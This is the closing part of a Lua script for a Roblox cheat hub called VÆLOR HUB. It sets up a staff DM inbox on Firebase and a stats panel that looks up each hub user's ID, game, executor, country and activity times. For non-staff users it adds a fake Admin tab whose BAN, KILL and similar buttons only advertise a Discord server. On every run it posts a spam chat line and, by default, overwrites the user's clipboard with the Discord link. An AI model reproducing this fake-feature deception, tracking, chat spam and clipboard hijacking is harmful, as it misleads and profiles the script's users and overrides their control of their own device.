	-- DMs tab: messages users sent from the Info tab. OWNER sees the OWNER inbox, ADMIN sees the ADMIN inbox.
	task.spawn(function()
		local dmTab = adminTabs.DMs
		local inbox = "/dms/" .. myLower
		dmTab:CreateParagraph({ Text = "Messages users sent to " .. myRank .. " from the Info tab. Only your own inbox is shown here.", TextSize = 11 })
		local countStat = dmTab:CreateStat({ Name = "Messages", Value = "0" })
		local cards, shown, first = {}, 0, true

		-- Reply: press "Reply" on a message, write the text below and press Send. The user gets it in his Inbox tab.
		local replyTo = nil
		local replyStat = dmTab:CreateStat({ Name = "Replying to", Value = "(press Reply on a message)" })
		local replyBox = dmTab:CreateTextbox({ Name = "Your reply", Placeholder = "write your reply here..." })
		local replyLast = 0
		dmTab:CreateButton({
			Name = "Send Reply",
			Description = "Sends your reply to the user's Inbox tab",
			ButtonText = "Send",
			Callback = function()
				if not replyTo then
					error("Press Reply on a message first.")
				end
				local text = clean(replyBox:GetText())
				if text == "" then
					error("Write your reply first.")
				end
				if os.clock() - replyLast < 3 then
					error("Wait a few seconds.")
				end
				local lname = string.lower(string.gsub(replyTo, "[^%w_]", ""))
				local okR = fb("POST", "/inbox/" .. lname .. ".json", {
					from = LocalPlayer.Name,
					display = LocalPlayer.DisplayName,
					rank = Library.GetStaffLabel(LocalPlayer.Name) or myRank,
					text = text,
					t = os.time(),
				})
				if not okR then
					error("Could not send. Add the \"inbox\" path to the Firebase rules.")
				end
				replyLast = os.clock()
				replyBox:SetText("")
				Loader:Notify({ Title = "Reply", Content = "Reply sent to @" .. replyTo, Type = "Success", Duration = 3 })
			end,
		})

		dmTab:CreateButton({
			Name = "Clear all",
			Description = "Deletes every message in your inbox",
			ButtonText = "Clear",
			Callback = function()
				fb("DELETE", inbox .. ".json")
				for key, card in pairs(cards) do
					card.Remove()
					cards[key] = nil
				end
				shown = 0
				countStat:SetValue("0")
			end,
		})
		dmTab:CreateSection({ Text = "Inbox (newest first)" })

		local function removeCard(key)
			if cards[key] then
				cards[key].Remove()
				cards[key] = nil
				shown -= 1
			end
		end

		local function poll()
			local ok, res = fb("GET", inbox .. ".json")
			if not ok or not res then
				return
			end
			local data = {}
			if type(res.Body) == "string" and res.Body ~= "" and res.Body ~= "null" then
				local okJ, dec = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
				if okJ and type(dec) == "table" then
					data = dec
				end
			end
			for key in pairs(cards) do
				if type(data[key]) ~= "table" then
					removeCard(key)
				end
			end
			for key, m in pairs(data) do
				if type(m) == "table" and not cards[key] and type(m.text) == "string" then
					local display = string.sub(tostring(m.display or m.name or "?"), 1, 40)
					local uname = string.sub(tostring(m.name or "?"), 1, 30)
					local body = string.sub(m.text, 1, 200)
					local card = dmTab:CreateDMCard({
						Display = display,
						Username = uname,
						Rank = string.sub(tostring(m.rank or ""), 1, 20),
						Text = body,
						Time = m.t,
						Order = 50 + math.max(0, os.time() + 3600 - (tonumber(m.t) or 0)),
						OnCopy = function()
							local copy = setclipboard or toclipboard
							if copy then
								pcall(copy, "@" .. uname)
							end
							Loader:Notify({ Title = "DMs", Content = "Copied @" .. uname, Type = "Success", Duration = 2, Force = true })
						end,
						OnReply = function()
							replyTo = uname
							pcall(function()
								replyStat:SetValue("@" .. uname)
							end)
							Loader:Notify({ Title = "Reply", Content = "Replying to @" .. uname .. ". Write below and press Send.", Type = "Info", Duration = 3, Force = true })
						end,
						OnDelete = function()
							task.spawn(fb, "DELETE", inbox .. "/" .. key .. ".json")
							removeCard(key)
							countStat:SetValue(tostring(shown))
						end,
					})
					if card then
						cards[key] = card
						shown += 1
						if not first then
							Loader:Notify({ Title = "DM from " .. display, Content = body, Type = "Info", Duration = 6, Force = true })
						end
					end
				end
			end
			first = false
			countStat:SetValue(tostring(shown), shown > 0 and theme.Warning or nil)
		end

		while cmdActive and not Loader._destroyed do
			pcall(poll)
			for _ = 1, 8 do
				if not cmdActive or Loader._destroyed then
					return
				end
				task.wait(1)
			end
		end
	end)

	adminTab = adminTabs.Stats
	adminTab:CreateSection({ Text = "Hub Stats" })
	local totalStat = adminTab:CreateStat({ Name = "Total users", Value = "-" })
	local onlineStat = adminTab:CreateStat({ Name = "Online now", Value = "-" })
	local todayStat = adminTab:CreateStat({ Name = "Active last 24h", Value = "-" })
	local execStat = adminTab:CreateStat({ Name = "Total executions", Value = "-" })
	local gameStat = adminTab:CreateStat({ Name = "Top game", Value = "-" })
	local exStat = adminTab:CreateStat({ Name = "Top executor", Value = "-" })

	adminTab:CreateButton({
		Name = "Refresh Stats",
		Description = "Loads the numbers above from the database",
		ButtonText = "Refresh",
		Callback = function()
			local data = loadUsers()
			local now = os.time()
			local total, online, today, execs = 0, 0, 0, 0
			local games, executors = {}, {}
			for _, u in pairs(data) do
				if type(u) == "table" then
					total += 1
					local last = tonumber(u.last) or 0
					if u.state == "online" and now - last < 600 then
						online += 1
					end
					if now - last < 86400 then
						today += 1
					end
					execs += tonumber(u.execs) or 0
					local g = tostring(u.gameName or u.gameId or "?")
					games[g] = (games[g] or 0) + 1
					local e = tostring(u.executor or "?")
					executors[e] = (executors[e] or 0) + 1
				end
			end
			totalStat:SetValue(tostring(total), theme.Success)
			onlineStat:SetValue(tostring(online), theme.Success)
			todayStat:SetValue(tostring(today))
			execStat:SetValue(tostring(execs))
			gameStat:SetValue(topOf(games))
			exStat:SetValue(topOf(executors))
		end,
	})

	adminTab:CreateSection({ Text = "User Lookup" })
	local lookupBox = adminTab:CreateTextbox({ Name = "Username", Placeholder = "Roblox username" })
	local lookupResult = adminTab:CreateParagraph({ Text = "Type a username and press Look up." })
	adminTab:CreateButton({
		Name = "Look up",
		ButtonText = "Look up",
		Callback = function()
			local query = validUser(lookupBox:GetText())
			local found
			for _, u in pairs(loadUsers()) do
				if type(u) == "table" and string.lower(tostring(u.name or "")) == query then
					found = u
					break
				end
			end
			if not found then
				lookupResult:SetText("No data for " .. query .. ".")
				return
			end
			local online = found.state == "online" and os.time() - (tonumber(found.last) or 0) < 600
			lookupResult:SetText(table.concat({
				"Username: " .. tostring(found.name) .. " (ID " .. tostring(found.uid) .. ")",
				"Game: " .. tostring(found.gameName or found.gameId or "?"),
				"Executor: " .. tostring(found.executor or "?") .. "   Hub: " .. tostring(found.version or "?"),
				"Executions: " .. tostring(found.execs or 0),
				"Country: " .. fmtCountry(found.country),
				"State: " .. (online and "Online" or "Offline"),
				"First seen: " .. fmtDate(found.first),
				"Last seen: " .. fmtDate(found.last),
			}, "\n"), theme.Text)
		end,
	})

	-- Contact switches (last section of Stats): what users can press on YOUR card in the Info tab.
	task.spawn(function()
		local statsTab = adminTabs.Stats
		statsTab:CreateSection({ Text = "My Contact Card (Info tab)" })
		statsTab:CreateParagraph({ Text = "Turn a switch OFF if people bother you. It is saved and applies to every hub user right away.", TextSize = 11 })
		local contactPath = "/contactcfg/" .. myLower .. ".json"
		local state = { dm = true, follow = true, join = true }
		local loaded = false
		local toggles = {}
		local function addToggle(key, name, desc)
			toggles[key] = statsTab:CreateToggle({
				Name = name,
				Description = desc,
				Default = true,
				Callback = function(on)
					if not loaded then
						return
					end
					state[key] = on == true
					task.spawn(fb, "PATCH", contactPath, { [key] = state[key] })
				end,
			})
		end
		addToggle("dm", "DM Button", "ON = users can DM you (messages appear in the DMs tab)")
		addToggle("follow", "Follow + Friend Request", "ON = users can open your profile to follow / send you a friend request")
		addToggle("join", "Join Button", "ON = users can join you from the Info tab when you are in Brookhaven")

		local ok, res = fb("GET", contactPath)
		if ok and res and type(res.Body) == "string" and res.Body ~= "" and res.Body ~= "null" then
			local okJ, d = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
			if okJ and type(d) == "table" then
				for key, tg in pairs(toggles) do
					if d[key] == false then
						state[key] = false
						pcall(function() tg:SetValue(false, true) end)
					end
				end
			end
		end
		loaded = true
	end)
end)()

-- The "Game Support" tab automatically lists the IDs above (no duplicate registration).

--==================================================================================================
-- ADMIN TAB (fake / display only) - created last so it is the final tab.
-- Every button only shows the Discord notification and does nothing else.
--==================================================================================================
if not (Library.GetCardTitle(LocalPlayer.Name) == "OWNER" or Library.GetCardTitle(LocalPlayer.Name) == "ADMIN") then
	local AdminTab = Loader:CreateTab("Admin")

	local lastAdminNotice = 0
	local function adminNotice()
		-- small debounce so spamming the buttons doesn't flood the screen with notifications
		if os.clock() - lastAdminNotice < 1.2 then
			return
		end
		lastAdminNotice = os.clock()
		Loader:Notify({
			Title = "ADMIN",
			Content = "JOIN DISCORD TO ACCESS ADMIN PANEL",
			Type = "Warning",
			Duration = 4,
			Force = true,
		})
	end

	AdminTab:CreateSection({ Text = "Admin" })

	-- Fake target selector (does nothing)
	AdminTab:CreateDropdown({
		Name = "Target Player",
		Options = function()
			local list = {}
			for _, p in ipairs(game:GetService("Players"):GetPlayers()) do
				table.insert(list, p.Name)
			end
			return list
		end,
		Callback = function()
			adminNotice()
		end,
	})

	local function fakeButton(name)
		AdminTab:CreateButton({
			Name = name,
			ButtonText = ">",
			Callback = adminNotice,
		})
	end

	fakeButton("Update List")
	fakeButton("BAN")
	fakeButton("KICK")
	fakeButton("BAN ALL")
	fakeButton("KICK ALL")
	fakeButton("KILL")
	fakeButton("KILL ALL")
	fakeButton("EXPLODE ALL")
	fakeButton("JAIL")
	fakeButton("UNJAIL")
	fakeButton("JAIL ALL")
	fakeButton("UNJAIL ALL")
	fakeButton("RAGDOLL")
	fakeButton("UNRAGDOLL")
	fakeButton("KILLPLUS")
	fakeButton("BACKROOMS")
	fakeButton("UNBACKROOMS")
	fakeButton("JUMPSCARE")
	fakeButton("ANNOUNCE")
	fakeButton("VERIFY")
end


-- close the start loader (progress -> 100%, fade out)
pcall(function()
	local e = (pcall(getgenv) and getgenv()) or _G
	if e.__VaelorBoot then
		e.__VaelorBoot.Finish()
	end
end)

Loader:Notify({
	Title = "VÆLOR HUB",
	Content = "Loader loaded successfully!",
	Type = "Success",
	Duration = 3,
})

-- Restore last tab (optional) + startup tasks ----------------------------------------------------
if Config:Get("rememberTab", false) then
	local lastKey = Config:Get("lastTab")
	local lastTab = lastKey and Loader:FindTabByKey(lastKey)
	if lastTab then
		Loader:SelectTab(lastTab, true)
	end
end

Loader:Log("Hub loaded (v" .. HUB_VERSION .. ")", "Success")
task.spawn(checkForUpdates, false)

-- "VÆLOR HUB EXECUTED" chat line: sent ONCE when the script runs, as ONE single chat message ----
-- Format: [@ x EXEC_AT_COUNT] + ☃️VÆLOR HUB EXECUTED☃️   (Roblox chat limit is 200 characters)
-- If the line wraps in your chat, lower EXEC_AT_COUNT; if the text sits too far left, raise it (max ~170).
local EXEC_AT_COUNT = 160
local EXEC_TEXT = "☃️VÆLOR HUB EXECUTED☃️"
task.spawn(function()
	if not game:IsLoaded() then game.Loaded:Wait() end
	task.wait(2)
	Library.SendChat(string.rep("@", EXEC_AT_COUNT) .. EXEC_TEXT)
end)

-- Welcome + Discord ---------------------------------------------------------
task.spawn(function()
	local StarterGui = game:GetService("StarterGui")
	local discord = DISCORD_LINK

	if setclipboard and Config:Get("copyDiscord", true) then
		pcall(setclipboard, discord)
	end

	pcall(function()
		StarterGui:SetCore("SendNotification", {
			Title = "ᴠÆʟᴏʀ",
			Text = "welcome to ᴠÆʟᴏʀ !!, Join discord to get more features",
			Duration = 30,
		})
	end)
end)

